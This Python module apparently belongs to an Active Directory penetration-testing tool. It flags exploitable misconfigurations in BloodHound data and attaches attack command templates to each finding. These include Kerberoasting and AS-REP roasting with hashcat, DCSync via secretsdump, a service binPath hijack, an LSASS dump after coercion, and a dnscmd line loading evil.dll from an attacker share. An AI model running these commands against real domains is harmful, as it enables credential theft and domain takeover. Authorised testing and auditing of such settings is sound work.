"""
Quick-win hunter: scans node properties and graph structure for
low-effort / high-impact findings that aren't "a path" so much as a single
exploitable misconfiguration. These are the same things an AD
pentest checklist looks for by hand - this just automates spotting them in
the ingested BloodHound data.
"""

from __future__ import annotations

from dataclasses import dataclass

import re

from .adcs import analyze as analyze_adcs
from .explain import get_edge_info
from .graphmodel import BHGraph, sid_has_suffix

HIGH_VALUE_HINTS = ("DOMAIN ADMINS", "ENTERPRISE ADMINS", "ADMINISTRATORS", "SCHEMA ADMINS")

# Tier-0-equivalent groups: membership alone is effectively domain compromise
# (SeBackupPrivilege -> NTDS.dit, service binPath -> SYSTEM on a DC, DNS DLL
# -> SYSTEM, Account Operators -> Tier-0 paths, MSOL/Azure sync creds).
TIER0_EQUIV_GROUPS = {
    "BACKUP OPERATORS": ("critical",
        "Backup Operators holds SeBackupPrivilege/SeRestorePrivilege on Domain Controllers - "
        "back up the registry hives or NTDS.dit and extract every hash offline.",
        "reg save HKLM\\SYSTEM sys.hiv & reg save HKLM\\SAM sam.hiv  (or via SeBackup: "
        "robocopy /b + secretsdump against the copied NTDS.dit)"),
    "SERVER OPERATORS": ("critical",
        "Server Operators can start/stop and reconfigure services on Domain Controllers - "
        "repoint a service binPath to your payload and get SYSTEM on the DC.",
        "sc.exe \\\\<dc> config <svc> binPath= \"cmd /c net user ...\"  (via services.py / bloodyAD)"),
    "PRINT OPERATORS": ("high",
        "Print Operators can log on to DCs and load printer drivers (SeLoadDriverPrivilege) - a known "
        "local-privesc and DC-logon primitive.",
        "Abuse SeLoadDriverPrivilege (EoPLoadDriver) after logging on to the DC."),
    "ACCOUNT OPERATORS": ("high",
        "Account Operators can modify most non-protected users/groups - a common stepping stone "
        "to control of a Tier-0-adjacent group or account (e.g. Exchange Windows Permissions).",
        "net rpc group addmem / bloodyAD to add or reset accounts you can control."),
    "DNSADMINS": ("high",
        "DnsAdmins members can load an arbitrary DLL into the DNS service on a Domain Controller, "
        "running as SYSTEM.",
        "dnscmd <dc> /config /serverlevelplugindll \\\\<you>\\share\\evil.dll ; restart DNS (or via bloodyAD)."),
    "AZURE ADMINS": ("high",
        "Azure Admins / the MSOL / AAD-Connect sync account can recover the stored directory-sync "
        "credentials, which often map to a privileged on-prem account.",
        "Extract the AAD Connect sync creds (AADInternals Get-AADIntSyncCredentials) on the sync host."),
}

_CRED_IN_DESC = re.compile(r"(?i)\b(pass(word|wd)?|pwd|pw|cred(s|entials)?)\b\s*(is|=|:)\s*"
                           r"(?=\S{0,64}[\d!@#$%^&*?_+~])\S{4,}")


@dataclass
class QuickWin:
    title: str
    severity: str  # "critical" | "high" | "medium"
    target: str
    detail: str
    command: str


# Tier-0 groups by SID suffix (same list the audit uses), checked transitively.
TIER0_SUFFIXES = ("-512", "-516", "-518", "-519", "-521", "-526", "-527", "-S-1-5-32-544",
                  "-S-1-5-32-548", "-S-1-5-32-549", "-S-1-5-32-550", "-S-1-5-32-551")


def _is_privileged(graph: BHGraph, nid: str) -> bool:
    data = graph.g.nodes.get(nid, {})
    if data.get("admincount") or data.get("highvalue") or sid_has_suffix(nid, TIER0_SUFFIXES + ("-500",)):
        return True
    for grp in graph.ancestors_via_memberof(nid):
        if sid_has_suffix(grp, TIER0_SUFFIXES) or graph.g.nodes.get(grp, {}).get("highvalue"):
            return True
        if "S-1-" not in grp.upper():
            name = (graph.g.nodes.get(grp, {}).get("name") or "").upper()
            if any(h in name for h in HIGH_VALUE_HINTS):
                return True
    return False


def is_service_managed_or_krbtgt(nid: str, props: dict) -> bool:
    """gMSA/MSA passwords are 120+ random chars (not crackable); krbtgt always has an SPN."""
    return (nid.upper().endswith("-502") or _ci_bool(props, "gmsa") or _ci_bool(props, "msa"))


def _is_domain_controller(graph: BHGraph, nid: str) -> bool:
    """Collector output has no boolean 'isdc' property on Computer objects
    in practice - a DC is identified the same way BloodHound itself does,
    by membership in the built-in DOMAIN CONTROLLERS group (which
    computers get via PrimaryGroupSID, or explicit group membership)."""
    props = graph.g.nodes.get(nid, {}).get("props", {})
    if _ci_bool(props, "isdc"):
        return True
    for _, dst, k in graph.g.out_edges(nid, keys=True):
        if k == "MemberOf":
            name = (graph.g.nodes.get(dst, {}).get("name") or "").upper()
            if "DOMAIN CONTROLLERS" in name:
                return True
    return False


def find_quick_wins(graph: BHGraph) -> list[QuickWin]:
    wins: list[QuickWin] = []
    g = graph.g

    for nid, data in g.nodes(data=True):
        if data.get("type") != "User":
            continue
        name = data.get("name", nid)
        props = data.get("props", {})
        enabled = data.get("enabled", True)
        if not enabled:
            continue

        hasspn = _ci_bool(props, "hasspn") and not is_service_managed_or_krbtgt(nid, props)
        if hasspn:
            sev = "critical" if _is_privileged(graph, nid) else "high"
            wins.append(QuickWin(
                title="Kerberoastable account" + (" (privileged!)" if sev == "critical" else ""),
                severity=sev,
                target=f"user {name}",
                detail=f"{name} has a Service Principal Name set, so any authenticated domain "
                       "user can request its Kerberos service ticket and crack it offline for "
                       "the account's plaintext password." + (
                           " This account is a privileged (admincount/high-value) principal, "
                           "so cracking it is a direct win." if sev == "critical" else ""
                       ),
                command=f"GetUserSPNs.py DOMAIN/user:pass -dc-ip <dc> -request -outputfile spns.txt   "
                        f"# then: hashcat -m 13100 spns.txt wordlist.txt   (target: {name})",
            ))

        dontreqpreauth = _ci_bool(props, "dontreqpreauth")
        if dontreqpreauth:
            sev = "critical" if _is_privileged(graph, nid) else "high"
            wins.append(QuickWin(
                title="AS-REP roastable account (no Kerberos preauth)",
                severity=sev,
                target=f"user {name}",
                detail=f"{name} has 'Do not require Kerberos preauthentication' set, so you can "
                       "request an AS-REP for it with no credentials at all and crack it offline.",
                command=f"GetNPUsers.py DOMAIN/{name.split('@')[0]} -no-pass -dc-ip <dc> -format hashcat -outputfile asrep.txt   "
                        f"# then: hashcat -m 18200 asrep.txt wordlist.txt   (target: {name})",
            ))

        pwdneverexpires = _ci_bool(props, "pwdneverexpires")
        admincount = bool(data.get("admincount"))
        if admincount and pwdneverexpires:
            wins.append(QuickWin(
                title="Privileged account with a password that never expires",
                severity="medium",
                target=f"user {name}",
                detail=f"{name} is a privileged (admincount) account whose password never "
                       "rotates - a good password-spray/reuse target and a sign of poor "
                       "Tier-0 hygiene.",
                command=f"nxc smb <targets> -u {name.split('@')[0]} -p <sprayed-password>",
            ))

        unconstrained = data.get("unconstrained_delegation") or _ci_bool(props, "unconstraineddelegation")
        if unconstrained and admincount is False:
            # noted separately for computers below; user-level unconstrained
            # delegation is rare but still worth flagging.
            pass

    for nid, data in g.nodes(data=True):
        if data.get("type") != "Computer":
            continue
        name = data.get("name", nid)
        props = data.get("props", {})

        if data.get("unconstrained_delegation") or _ci_bool(props, "unconstraineddelegation"):
            if not _is_domain_controller(graph, nid):
                wins.append(QuickWin(
                    title="Computer configured for unconstrained delegation",
                    severity="critical",
                    target=f"computer {name}",
                    detail=f"{name} is trusted for unconstrained delegation, which caches a full "
                           "TGT in memory for every account that authenticates to it. Coerce a "
                           "Domain Controller or privileged account to connect, then dump the TGT.",
                    command=f"Coercer coerce -l <you> -t {name} -u user -p pass -d DOMAIN   "
                            f"# then dump LSASS on {name} for the cached TGT",
                ))

        if not _ci_bool(props, "haslaps") and _ci_bool(props, "enabled", default=True):
            # Only flag this once per domain-ish summary rather than per
            # computer, to avoid spamming the output when LAPS is simply
            # not deployed; still useful listed with 'low' noise.
            pass

    # Everyone-ish/Domain Users with dangerous rights on high-value targets.
    broad_principal_hints = ("EVERYONE", "DOMAIN USERS", "AUTHENTICATED USERS")
    dangerous_rights = {"GenericAll", "GenericWrite", "WriteDacl", "WriteOwner", "AllExtendedRights",
                         "ForceChangePassword", "AddMember", "DCSync"}
    for u, v, k, edata in g.edges(keys=True, data=True):
        if k not in dangerous_rights:
            continue
        src_name = (g.nodes.get(u, {}).get("name") or "").upper()
        if any(h in src_name for h in broad_principal_hints):
            dst_data = g.nodes.get(v, {})
            dst_name = dst_data.get("name", v)
            sev = "critical" if dst_data.get("highvalue") or dst_data.get("admincount") else "high"
            info = get_edge_info(k)
            wins.append(QuickWin(
                title=f"Broad group holds {k} on a sensitive object",
                severity=sev,
                target=f"{dst_data.get('type', '?')} {dst_name}",
                detail=f"{g.nodes.get(u, {}).get('name', u)} (every authenticated user, "
                       f"effectively) holds {k} on {dst_name}. " + info.sentence.format(
                           source="any domain user", target=dst_name),
                command=info.abuse.format(source="<any-domain-user>", target=dst_name),
            ))

    # Standalone DCSync not already via a privileged group (surfaced
    # directly, since it's the single highest-impact quick win there is).
    for u, v, k, edata in g.edges(keys=True, data=True):
        if k != "DCSync":
            continue
        src = g.nodes.get(u, {})
        if _is_privileged(graph, u):
            continue  # already expected/obviously privileged - not a "surprise" quick win
        src_type = src.get("type", "Base")
        src_name = src.get("name", u)
        if src_type == "Group":
            how = (f"Any member of the group {src_name} can run this - get/compromise a "
                   f"user in that group first, then: secretsdump.py DOMAIN/<member-of-{src_name}>@<dc> -just-dc")
        else:
            how = f"secretsdump.py DOMAIN/{src_name.split('@')[0]}@<dc> -just-dc"
        wins.append(QuickWin(
            title="Non-obviously-privileged principal holds DCSync rights",
            severity="critical",
            target=f"domain {g.nodes.get(v, {}).get('name', v)}",
            detail=f"{src_name} ({src_type}) holds GetChanges+GetChangesAll on the domain without "
                   "being an obvious Tier-0 member - an easy-to-miss full domain compromise path.",
            command=how,
        ))

    # Password-in-description: one of the most common AD footholds.
    for nid, data in g.nodes(data=True):
        if data.get("type") not in ("User", "Computer"):
            continue
        props = data.get("props", {})
        desc = _ci_str(props, "description")
        if desc and _CRED_IN_DESC.search(desc):
            name = data.get("name", nid)
            wins.append(QuickWin(
                title="Credential in account description",
                severity="high",
                target=f"{data.get('type','?').lower()} {name}",
                detail=f"{name}'s description field looks like it contains a password. Descriptions "
                       "are readable by any authenticated user over LDAP - a free credential and a "
                       "classic foothold/password-spray seed. (Value withheld; read it from the dump.)",
                command=f"nxc ldap <dc> -u USER -p PASS --query \"(samaccountname={name.split('@')[0]})\" description "
                        "   # or read the *_users.json description field directly",
            ))

    # Tier-0-equivalent group membership (Backup/Server/Print/Account Operators,
    # DnsAdmins, Azure Admins) - domain compromise from the group alone.
    for nid, data in g.nodes(data=True):
        if data.get("type") != "Group":
            continue
        gname = (data.get("name") or "").upper().split("@")[0].strip()
        spec = TIER0_EQUIV_GROUPS.get(gname)
        if not spec:
            continue
        sev, why, cmd = spec
        members = [m for m in g.predecessors(nid)
                   if any(k == "MemberOf" for k in g.get_edge_data(m, nid) or {})]
        live = [m for m in members
                if g.nodes.get(m, {}).get("type") in ("User", "Computer", "Group")
                and g.nodes.get(m, {}).get("enabled", True) is not False]
        if not live:
            continue
        member_names = ", ".join(sorted(g.nodes.get(m, {}).get("name", m) for m in live)[:6])
        wins.append(QuickWin(
            title=f"Tier-0-equivalent group membership ({gname.title()})",
            severity=sev,
            target=f"group {data.get('name', nid)}",
            detail=f"{why} Members: {member_names}.",
            command=cmd,
        ))

    # AD CS ESC quick wins (enrol/template/CA abuse).
    for f in analyze_adcs(graph):
        wins.append(QuickWin(
            title=f"AD CS {f.title}",
            severity=f.severity,
            target="; ".join(f.objects),
            detail=f.detail,
            command=f.command,
        ))

    return _dedupe(wins)


def _ci_bool(props: dict, key: str, default: bool = False) -> bool:
    lower_map = {k.lower(): v for k, v in props.items()} if isinstance(props, dict) else {}
    val = lower_map.get(key.lower(), default)
    if isinstance(val, str):
        return val.strip().lower() in ("true", "1", "yes")
    return bool(val)


def _ci_str(props: dict, key: str) -> str:
    if not isinstance(props, dict):
        return ""
    for k, v in props.items():
        if k.lower() == key.lower():
            return v if isinstance(v, str) else ""
    return ""


def _dedupe(wins: list[QuickWin]) -> list[QuickWin]:
    seen = set()
    out = []
    for w in wins:
        # one DCSync win per principal, not per domain: collapsing them by
        # target hid every DCSync holder but the first
        sig = (w.title, w.target, w.detail if "DCSync" in w.title else "")
        if sig in seen:
            continue
        seen.add(sig)
        out.append(w)
    severity_order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    out.sort(key=lambda w: severity_order.get(w.severity, 9))
    return out
